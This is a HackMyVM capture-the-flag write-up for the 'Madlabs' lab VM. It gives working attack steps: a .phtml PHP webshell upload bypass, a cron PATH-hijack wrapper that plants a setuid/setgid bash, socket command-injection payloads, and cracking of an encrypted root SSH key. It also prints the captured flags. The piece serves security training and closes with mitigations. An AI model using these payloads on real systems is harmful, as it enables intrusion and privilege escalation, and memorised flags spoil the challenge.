---
layout: page
title: "Madlabs - HackMyVM Writeup"
subtitle: "Apache .phtml upload bypass, cron PATH hijack, Unix-socket command injection and an encrypted root SSH key"
permalink: /ctf/writeups/hackmyvm/madlabs/
platform: hackmyvm
machine_name: "Madlabs"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Madlabs" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Madlabs</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: TCP 22 OpenSSH and TCP 80 Apache"] --> B["Mad Labs dashboard and .raw upload form"]
    B --> C["upload.php extension blacklist omits .phtml"]
    C --> D["Upload cmd.phtml and execute commands as www-data"]
    D --> E["reanimator_core cron calls date, awk, cut by bare name"]
    E --> F["Upload date wrapper in first PATH directory"]
    F --> G["Cron copies bash to /var/crash with mode 6775"]
    G --> H["euid=igor and egid=igor; read igor home and reach socket"]
    H --> I["reanimate.sock builds os.popen command from STATUS ID"]
    I --> J["Command injection as frankenstein; capture user flag and encrypted root key"]
    J --> K["Validate themed passphrase candidate with ssh-keygen"]
    K --> L["Target-side localhost root SSH; capture root flag"]
    L --> M["Remove wrappers, helpers, SUID shell and key copy; verify baseline"]
```

> [!NOTE]
> Madlabs is an Easy HackMyVM Linux machine by `eMVee`, themed around a
> Halloween medical laboratory. The chain moves through four identities:
> `www-data` via a PHP extension-blocklist bypass, `igor` via a cron `PATH`
> hijack, `frankenstein` via Unix-socket command injection, and `root` via an
> encrypted root SSH key stored in `frankenstein`'s home. Every step was solved
> independently and reproduced by an automated solver. This article covers the
> final validated path and the evidence captured from the target.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The VM was imported into VirtualBox as `Madlabs-HMV` and attached to the
host-only network `192.168.56.1/24`. VirtualBox DHCP, WSL ARP inspection, and the
guest console agreed on `192.168.56.114` for MAC `08:00:27:71:B2:92`.

A full TCP connect scan found only two open ports:

```bash
nmap -sT -p- -n -Pn -T4 --min-rate 2000 --max-retries 1 \
  --host-timeout 180s --reason -oA full-tcp 192.168.56.114
```

```text
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack
80/tcp open  http    syn-ack
```

A targeted script/version scan identified:

```text
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.66 ((Ubuntu))
|_http-title: Mad Labs | Medical Dashboard
```

The host is `madlabs`, running Ubuntu 26.04.1 LTS with kernel
`7.0.0-38-generic`. No UDP scan was run because the initial surface was
web-only; a target-side listener check later showed only the expected DHCP and
localhost DNS/chrony UDP sockets.

### 2. Web Application Discovery

`GET /` returns the 5,608-byte static landing page titled
**Mad Labs | Medical Dashboard**. The page advertises a medical scan upload
form and names two useful application details:

```text
Server Location: /opt/laboratory/reanimator_core
Certified by user: igor
```

The upload form uses multipart field `medical_scan`. The page claims that only
`.raw` files are accepted, and `js/main.js` backs that up in the browser:

```javascript
const allowedExtension = /(\.raw)$/i;
if (filePath && !allowedExtension.exec(filePath)) {
    statusDiv.innerHTML = "... Only validated .raw biometric structures ...";
    return false;
}
```

That check is purely client-side. The server endpoint is `upload.php`:

```bash
curl -s http://192.168.56.114/upload.php -o upload.php
```

The handler reveals the real restriction:

```php
$target_dir = "/var/www/html/uploads/";
...
$file_name = $_FILES["medical_scan"]["name"];
$target_file = $target_dir . basename($file_name);
$file_ext = strtolower(pathinfo($file_name, PATHINFO_EXTENSION));

$blacklist = array("php", "php3", "php4", "php5", "php7", "phps", "phar", "inc");

if (in_array($file_ext, $blacklist)) {
    echo "... Malicious extension detected ...";
} else {
    if (move_uploaded_file($_FILES["medical_scan"]["tmp_name"], $target_file)) {
        echo "[SUCCESS] Core tissue scan loaded into matrix: " . htmlspecialchars($file_name) . "</p>";
    }
}
```

`/uploads/` is served directly by Apache with autoindex enabled and was initially
empty. The backend blocks common PHP suffixes but omits `.phtml` and `.pht`,
which Apache still passes to its PHP handler.

Two other files round out the web application picture:

- `js/main.js` fetches `js/voltage_metrics.json` every five seconds.
- `js/voltage_metrics.json` is rewritten each minute and contains fields
  `voltage`, `coverage`, and `core_status`. The `Server Location` named in the
  page is `/opt/laboratory/reanimator_core`.

That combination is the first link between the web app and a scheduled job.

---

## Phase 2: Upload Bypass to www-data

Because the client-side regex runs only in the browser, a direct multipart
request controls the filename:

```bash
cat > cmd.phtml <<'EOF'
<?php passthru($_GET["c"] ?? "id"); ?>
EOF

curl -s -F 'medical_scan=@cmd.phtml;filename=cmd.phtml' \
  http://192.168.56.114/upload.php
curl -s 'http://192.168.56.114/uploads/cmd.phtml?c=id'
```

The upload returns the normal success banner and the webshell returns:

```text
[SUCCESS] Core tissue scan loaded into matrix: cmd.phtml
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Manual trial files confirmed the extension rules: `.raw` files stored but did
not execute, while `.phtml` and `.pht` executed as PHP. Early probes also
included `.htaccess` and plain text files for behavior checks; all were removed
during cleanup.

From `www-data`, basic host enumeration showed a small set of custom users and
one custom group:

```text
frankenstein:x:1000:1000:Frankenstein:/home/frankenstein:/bin/bash
igor:x:1001:1001::/home/igor:/bin/bash
madmanagers:x:1002:igor,frankenstein
```

The laboratory directory described in the page is readable in part:

```text
/opt/laboratory/                 igor:madmanagers         0775
├── reanimator_core              igor:madmanagers         0755  1,356 B
├── reanimate_service.py         frankenstein:madmanagers 0660  1,068 B
└── monsters/                    frankenstein:madmanagers 0770
    └── 1818.status               frankenstein:madmanagers 0660  66 B
```

`reanimator_core` is world-readable:

```bash
#!/bin/bash
JSON_OUTPUT="/var/www/html/js/voltage_metrics.json"

TIME_SEED=$(date +%s)
BASE_CALC=$(( (TIME_SEED * 73 + 101) % 2000 ))
...
RAW_VOLTAGE=$(echo "$VOLTAGE_INT" | awk '{print substr($1,1,3)"."substr($1,4,1)}')
CLEAN_VOLTAGE=$(echo "$RAW_VOLTAGE" | cut -d'.' -f1)
```

The script calls `date`, `awk`, and `cut` without absolute paths. The comment
header says it wakes from cron every minute, and the metrics file's changing
timestamp confirmed that.

---

## Phase 3: www-data to igor through Cron PATH Hijacking

### 1. Locating the Cron Context

`/etc/crontab` and `/etc/cron.d` contained only standard package jobs. The
relevant job is in `igor`'s user crontab; only one line is needed:

```text
/var/spool/cron/crontabs/igor:28
* * * * * /opt/laboratory/reanimator_core
```

The crontab directory is `drwx-wx--T root:crontab`; the file is
`-rw------- igor:crontab`, 1,220 bytes. It was not modified.

A wrapper named `date` was uploaded into `/var/www/html/uploads/` and made
executable. When cron invoked `reanimator_core`, the wrapper's own log answered
the two critical questions - identity and `PATH`:

```text
hit name=date uid=1001 euid=1001 groups=1001 1002 pwd=/home/igor
path=/var/www/html/uploads:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Three facts follow directly:

1. Cron runs the script as `uid=1001(igor)` with supplementary group
   `1002(madmanagers)` and working directory `/home/igor`.
2. `/var/www/html/uploads` is the first `PATH` entry and is writable by
   `www-data`.
3. A file named `date` (or `awk` or `cut`) in the upload directory is executed
   before the real utility.

### 2. From Cron Identity to a Useful Shell

Because the uploads directory does not set a special group, the cron process
creates any copied file with owner/group `igor:igor`. The final wrapper copies
`/bin/bash` to `/var/crash/.madlabs_igor_bash`, applies mode `6775`, records
`id`, and then delegates to the real `/usr/bin/date` so the monitoring script
still completes:

```bash
#!/bin/bash
if [ ! -e /var/crash/.madlabs_igor_bash ]; then
  /bin/cp /bin/bash /var/crash/.madlabs_igor_bash 2>/dev/null
  /bin/chmod 6775 /var/crash/.madlabs_igor_bash 2>/dev/null
  /usr/bin/id > /var/crash/.madlabs_probe.log 2>&1
fi
exec /usr/bin/date "$@"
```

Why `/var/crash` and why `6775`:

- `/tmp` is sticky and not a durable place for a planted helper; `/dev/shm` is
  `nosuid`, so a setuid/setgid binary placed there would not gain privileges.
- `/var/crash` is world-writable, sticky, and does not suppress setuid/setgid.
- The wrapper runs with cron's user and group (`igor:igor`), so the copied bash
  is owned by `igor:igor`. Mode `6775` gives both setuid and setgid bits for
  that owner and group.

During manual exploration the first helper was created `4755`. It provided
`euid=igor`, which was enough to read `/home/igor/.bash_history`, but not enough
to traverse `/run/madlabs` (`drwxrwx--- frankenstein:igor`). After confirming the
socket group requirement, a fresh helper was created with mode `6775`. The
resulting identity from the `www-data` webshell was:

```text
-rwsr-sr-x 1 igor igor 1540520 /var/crash/.igor_suid_bash
uid=33(www-data) gid=33(www-data) euid=1001(igor) egid=1001(igor) groups=33(www-data)
```

Both the effective user and effective group are `igor`. The automated solver
applies `6775` on the first cron tick; its final run created the helper in
20.11 seconds and verified both `euid=1001(igor)` and `egid=1001(igor)`.

### 3. Igor's Home and the Socket Hint

With `euid=igor`, `/home/igor` becomes readable:

```text
-rw------- 1 igor igor 151 Oct 24 21:10 .bash_history
```

The history contained the operational path used by the lab author:

```text
ls -la /opt/laboratory/
cat /opt/laboratory/reanimator_core
ls -la /run/madlabs/
echo "STATUS:1818" | socat - UNIX-CONNECT:/run/madlabs/reanimate.sock
```

This exposed the Unix socket path and the magic monster ID `1818`. The cron
process's supplementary group `madmanagers` also allowed it to copy
`/opt/laboratory/reanimate_service.py` and
`/opt/laboratory/monsters/1818.status` into `/var/crash` for inspection. Those
copies matched the live SHA-256 hashes and were removed during cleanup.

---

## Phase 4: igor to frankenstein through Unix-Socket Command Injection

The socket belongs to a systemd service:

```ini
[Service]
Type=simple
User=frankenstein
Group=igor
UMask=0007
RuntimeDirectory=madlabs
RuntimeDirectoryMode=0770
WorkingDirectory=/opt/laboratory
ExecStart=/usr/bin/python3 /opt/laboratory/reanimate_service.py
Restart=always
```

The runtime directory and socket are both group-`igor`, mode `0770`:

```text
drwxrwx--- 2 frankenstein igor /run/madlabs
srwxrwx--- 1 frankenstein igor /run/madlabs/reanimate.sock
```

That explains why `egid=igor` was essential. The service accepts one line per
connection and builds a shell command directly from it:

```python
if data.startswith("STATUS:"):
    _, monster_id = data.split(":", 1)
    cmd = f"cat /opt/laboratory/monsters/{monster_id}.status 2>/dev/null"
    stream = os.popen(cmd)
    output = stream.read()
    ...
    conn.sendall(output.encode('utf-8'))
```

`os.popen` invokes `/bin/sh -c`. A normal status request is:

```text
STATUS:1818
STATUS: SUCCESSFUL REANIMATION | BRAIN REFITTING REJECTED BY HOST
```

Because `monster_id` is split at only the first colon and never quoted, a
payload with a semicolon and a trailing comment executes arbitrary shell syntax:

```text
STATUS:1818; id; #
```

The service constructs:

```sh
cat /opt/laboratory/monsters/1818; id; #.status 2>/dev/null
```

and returns:

```text
uid=1000(frankenstein) gid=1001(igor) groups=1001(igor),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),1002(madmanagers)
```

The service reads at most 1,024 bytes in a single `recv`, so long payloads can
truncate. The solver avoids that limit by uploading small Python helpers and
sending only a short command over the socket. The socket helper connects to
`/run/madlabs/reanimate.sock`, sends a base64-decoded argument, shuts down the
write side, and prints the response.

As `frankenstein`, the home directory contains the next two objectives:

```text
-rw------- 1 frankenstein frankenstein    0  authorized_keys
-r-------- 1 frankenstein frankenstein 1876  id_rsa_root
-rw------- 1 frankenstein frankenstein  978  known_hosts
-rw-r--r-- 1 frankenstein frankenstein  142  known_hosts.old
-rw-rw-r-- 1 frankenstein frankenstein 1799  user.txt
```

The user flag is captured through the socket as base64:

```text
STATUS:1818; base64 -w0 /home/frankenstein/user.txt; #
```

Decoded bytes: 1,799 bytes with 38 LF line endings. The file contains ASCII art
and one `HMV{...}` token at offset 1,739. The solver writes the exact raw file
and a 60-byte normalized file containing the token plus LF.

---

## Phase 5: frankenstein to root

### 1. Encrypted Root Key in a User Home

`id_rsa_root` is an encrypted OpenSSH private key:

| Property | Value |
|----------|-------|
| Path | `/home/frankenstein/.ssh/id_rsa_root` |
| Size / mode | 1,876 B / `0400 frankenstein:frankenstein` |
| SHA-256 | `c543b92fa32d5320abdee989f470d05f0c3b9e2ede0465238e9467ce8615f311` |
| Derived fingerprint | `SHA256:R2dexbDDhhIF5808BDtL6NyveMERZqSTC5zg39DzY8k` |
| Comment / type | `root@madlabs`, 2048-bit RSA |

The matching public key is already installed in `/root/.ssh/authorized_keys`
(394 bytes, one line, `0600`, baseline and untouched). The private key is
protected by a short, theme-related passphrase. Rather than a full rockyou run,
the solver tests a small 45-entry Halloween-themed candidate list with
`ssh-keygen` inside the `frankenstein` context:

```bash
/usr/bin/ssh-keygen -y -P "$candidate" -f /var/crash/.madlabs_key
```

A candidate is accepted only if the derived public key matches the expected
fingerprint. On success, `ssh-keygen -p` creates a temporary copy without a
passphrase. No candidate value is printed or logged; the first entry in the
embedded list succeeded on the validation run.

### 2. Root SSH on the Target

The solver runs OpenSSH **on the target**, as `frankenstein`, to the target's
own SSH daemon. This uses the pre-existing root key relationship and adds
nothing to `/root/.ssh/authorized_keys`:

```bash
HOME=/home/frankenstein /usr/bin/ssh -F /dev/null \
  -i /var/crash/.madlabs_key \
  -o IdentitiesOnly=yes -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
  root@127.0.0.1 '<remote commands>'
```

The remote commands verify the root identity, service state, and seven
protected file hashes, then return `/root/root.txt` as base64:

```text
uid=0(root) gid=0(root) groups=0(root)
systemctl is-active reanimate -> active
/root/root.txt -> 458 bytes, 14 LF, token at offset 409
```

The solver validates the token, writes the raw file as `root.txt` and the
token plus LF as `root.flag` (49 bytes), then closes the connection. The target
private key copy is removed during cleanup.

### 3. Other Escalation Checks

No independent second root path was found or needed:

- **sudo:** `frankenstein` has `(ALL : ALL) ALL` in sudoers, but
  `sudo -n -l` returns `sudo: interactive authentication is required`. No
  `frankenstein` password was recovered; this was not a passwordless route.
- **SUID/SGID:** only standard Ubuntu binaries were present outside the
  temporary engagement helpers. No challenge-specific SUID root binary existed.
- **File capabilities:** only stock `snap-confine`, `gst-ptp-helper`, and
  `ping` capabilities.
- **Cron/systemd:** only the intended `igor` job and `reanimate.service` were
  relevant; no service units, timers, or cron drop-ins were writable.
- **Packages/kernel:** OpenSSH `10.2p1`, Apache `2.4.66`, and the host kernel
  were not assumed vulnerable from version strings; no CVE-based route was used.

---

## Phase 6: Cleanup and Verification

### 1. Manual Cleanup

All manual artifacts were removed before the final solver run:

- Web probes and helpers in `/var/www/html/uploads/`: `.htaccess`, `cmd.phtml`,
  `hprobe.pht`, `hprobe.phtml`, `probe1.raw`, `probe_php.php.raw`,
  `probe_php.raw`, `probe_txt.txt`, `date`, `awk`, `cut`, `inspect_user.py`,
  `payload.txt`, and `sock_send.py`.
- `/var/crash`: `.frank_bash`, `.igor_suid_bash`, `.madlabs_key`, copied
  wrappers (`date`, `awk`, `cut`), probe logs, the copied service file, and the
  `monsters_copy/` directory.
- Wrapper copies in `/tmp`, `/var/tmp`, and `/dev/shm`.

The two pre-existing files in `/var/crash` were left untouched:

```text
_opt_laboratory_reanimate_service.py.1000.crash   19,113 B   frankenstein:frankenstein 0640
kdump_lock                                       0 B        root:root
```

Manual verification confirmed an empty uploads directory, only the two original
crash files, no wrappers, all protected hashes unchanged, the cron line
untouched, and the service active.

### 2. Solver Cleanup

The solver runs cleanup in a `finally` path whenever the webshell was
installed. It removes the helper scripts, the cron wrapper, the SUID/SGID bash,
the probe log, and the target key copy, then deletes `cmd.phtml` last by
requesting it through the webshell. It requires:

```text
cleanup.verified: true
cleanup.errors: []
cleanup.uploads_before_self_delete: ["cmd.phtml"]
cleanup.crash_after_cleanup: ["_opt_laboratory_reanimate_service.py.1000.crash", "kdump_lock"]
cleanup.readable_baseline_hashes_ok: true
cleanup.crash_dir_clean: true
cleanup.webshell_404: true
cleanup.uploads_empty: true
cleanup.index_ok: true
cleanup.voltage_refresh_ok: true
root_baseline_hashes_ok: true
```

Voltage JSON refresh (`Last-Modified` later than the pre-delete timestamp) was
confirmed 60.19 seconds after webshell deletion, proving `reanimator_core` ran
normally after the planted wrapper was removed.

### 3. Final Baseline

| Path | Baseline SHA-256 |
|------|------------------|
| `/opt/laboratory/reanimate_service.py` | `1fd6ade5287f8e3df667c8e5e04ca1c39a9107fca3523121347a426aa42bc1f7` |
| `/opt/laboratory/reanimator_core` | `2a39ac4816d0a86f6fcfa5ff77eec78b2dc846c6f8ac61716b4ab8aa40c5f164` |
| `/opt/laboratory/monsters/1818.status` | `f6b4ed0c7053c40eaf096708d892b79b8091ba94a8560562824f51e2ad350b9d` |
| `/var/www/html/upload.php` | `ecb31434346b481a1f3cbe33e01b7169c4e7060af4ec5e5b07283509605701fc` |
| `/var/www/html/index.html` | `300229ff683cc2d6d156f269f227df3c0849f9249af100aa4e39c2287bdb97db` |
| `/var/www/html/js/main.js` | `6ee626542520deb43f22d895169d70b360c51471438cde73793609a01c5f6c5a` |
| `/etc/systemd/system/reanimate.service` | `9c24ee88ca26a1a3ecc54b8d39cf18f102615cadfff931b2c27fef01f7e91c16` |

A separate root SSH and HTTP check after the solver run confirmed the same
state: uploads empty, `/var/crash` clean, no wrappers or `.madlabs*` artifacts,
all seven hashes unchanged, cron line 28 intact, service active, socket `0770`,
no extra SUID/SGID binaries, `/uploads/cmd.phtml` returning 404, and `/uploads/`
returning HTTP 200 with an empty listing.

**Residual caveats:** directory mtimes for `/var/www/html/uploads` and
`/var/crash` changed to `Dec 20 01:26` and were not backdated. The pre-existing
files in `/var/crash` and directory `/var/www/html` retained their original
timestamps. Standard Apache, cron, systemd, and auth logs retain normal entries
from the testing. The pre-existing crash dump was not read or altered. No
webshell, wrapper, helper, SUID/SGID copy, root key copy, authorized key,
sudoers change, `/etc/passwd` change, or cron edit remains.

No browser or desktop screenshots were captured because the solve was entirely
HTTP and terminal based; the canonical evidence is text logs and hashes. No
target or public-site screenshot was fabricated for presentation.

---

## Phase 7: Automated Exploitation

The companion package includes `tools/madlabs_solver.py`, a pure
standard-library solver that repeats the complete path. It uses HTTP requests
for the upload/webshell and small Python helpers for the socket and root-key
stages. No third-party packages, `requests`, `curl`, `socat`, or reverse-shell
listener are required.

Example invocation against a clean Madlabs VM:

```bash
python3 tools/madlabs_solver.py 192.168.56.114 \
  --out /path/to/private/madlabs-run
```

Useful options:

```text
--port PORT        HTTP port (default: 80)
--out DIR          output directory (default: ./madlabs_solver_run)
--timeout SEC      HTTP timeout in seconds (default: 30.0)
--cron-wait SEC    maximum wait for cron PATH hijack (default: 90.0)
--refresh-wait SEC maximum wait for post-cleanup metrics refresh (default: 80.0)
--wordlist FILE    optional passphrase candidate file, one per line
```

The solver performs preflight checks on `/`, `/upload.php`,
`/js/voltage_metrics.json`, and `/uploads/`; aborts if the target is not a clean
Madlabs baseline; confirms `www-data`; waits for the `igor` shell; verifies
socket injection as `frankenstein`; writes raw and normalized flags only to the
private output directory; verifies root identity and protected hashes; and runs
cleanup and post-cleanup checks in a `finally` path. Progress output contains
only byte lengths and SHA-256 hashes.

The live validation run started at `2026-12-20T01:26:58Z` and finished at
`2026-12-20T01:28:21Z` with exit code 0 and elapsed time 82.41 seconds:

- cron wrapper created the `igor` shell in 20.11 seconds;
- socket injection returned `uid=1000(frankenstein)`;
- root key decrypted on candidate 1;
- root SSH returned `uid=0(root)` and all protected hashes matched;
- user and root flag hashes matched the manual captures;
- cleanup verified 60.19 seconds after webshell deletion;
- an independent root SSH/HTTP check confirmed the clean baseline.

The solver source SHA-256 is
`6615f2e18c7d14c40a69e80e50ac589f29269279bae24ba40afaf9b40e5a586f`
(31,429 bytes), and `python3 -m py_compile tools/madlabs_solver.py` passed.

---

## Flags

| Tier | Flag | Raw file |
|------|------|----------|
| User | `HMV{tr1ck_0r_tr34t_g1v3_m3_r00t_0r_1_t4k3_0v3r_y0ur_syst3m}` | `/home/frankenstein/user.txt` |
| Root | `HMV{n0t_4_gh0st_j1st_4_r00t_us3r_1n_y0ur_syst3m}` | `/root/root.txt` |

The user raw file is 1,799 bytes (38 LF) and its `.flag` file is 60 bytes; the
root raw file is 458 bytes (14 LF) and its `.flag` file is 49 bytes. Both raw
files include ASCII art around the single token; the `.flag` files contain the
token plus a trailing LF. Exact hashes are recorded in the package evidence.

---

## Key Takeaways & Mitigation

1. **Enforce upload policy server-side with an allowlist.** The `.raw` warning
   existed only in JavaScript and `upload.php` used a short suffix blacklist
   that missed `.phtml` and `.pht`. Validate the real MIME type and extension
   against a strict allowlist, generate a server-side filename, store uploads
   outside the webroot, and disable PHP execution in any user-upload directory.
2. **Use absolute paths and a fixed, safe `PATH` in cron scripts.** The
   monitoring job called `date`, `awk`, and `cut` by bare name while cron's
   `PATH` started with the web-writable upload directory. Use absolute
   executables (for example `/usr/bin/date`) and a `PATH` that contains no
   directory writable by a less-privileged service account.
3. **Never construct shell commands from socket input.** `monster_id` was
   interpolated into an `os.popen` string. Use an argument list with
   `shell=False`, validate the ID against an exact allowlist (for example
   digits only), and handle errors per connection. An unexpected ID should not
   become shell syntax.
4. **Do not store a root credential in a user's home.** The encrypted
   `id_rsa_root` key in `frankenstein`'s `.ssh` directory gave `root` access
   after a short passphrase guess. Root should not have a private key shared
   with another account; use separate per-principal keys, strong passphrases,
   and rotation. Place sensitive key material outside user-readable homes.
5. **Do not rely on file modes alone across service boundaries.** The
   `0770` socket and directory were meant to restrict access to
   `frankenstein:igor`, but a process that obtains `egid=igor` can connect. Keep
   service accounts isolated, avoid shared groups where possible, and do not
   let a web-writable directory appear first in a privileged cron `PATH`.
6. **Validate least privilege and remove unnecessary sudo grants.** The broad
   `(ALL : ALL) ALL` rule for `frankenstein` was protected here only by a
   password, but it is still a high-value target if credentials leak. Grant
   only specific commands, use `NOEXEC`/argument restrictions where supported,
   and audit group memberships such as `madmanagers`.
7. **Make cleanup and verification part of the test.** Temporary webshells,
   wrappers, SUID copies, helper scripts, key copies, and probe files were
   removed and verified by hash/list checks. Directory mtimes and audit-log
   entries from the test remain and should be reported honestly rather than
   hidden.

---

## Sources

- [HackMyVM - Madlabs](https://hackmyvm.eu/machine/Madlabs/)
- [VulnQuest package evidence](https://github.com/vulnquest58/Writeups_Vulnquest/tree/main/HMV/Linux/Madlabs)
- [Python `os.popen` documentation](https://docs.python.org/3/library/os.html#os.popen)
- [Python `subprocess` security considerations](https://docs.python.org/3/library/subprocess.html#security-considerations)
- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OpenSSH `ssh-keygen` manual](https://man.openbsd.org/ssh-keygen)

---

*Writeup by: vulnquest58 | Date: 20 December 2026*
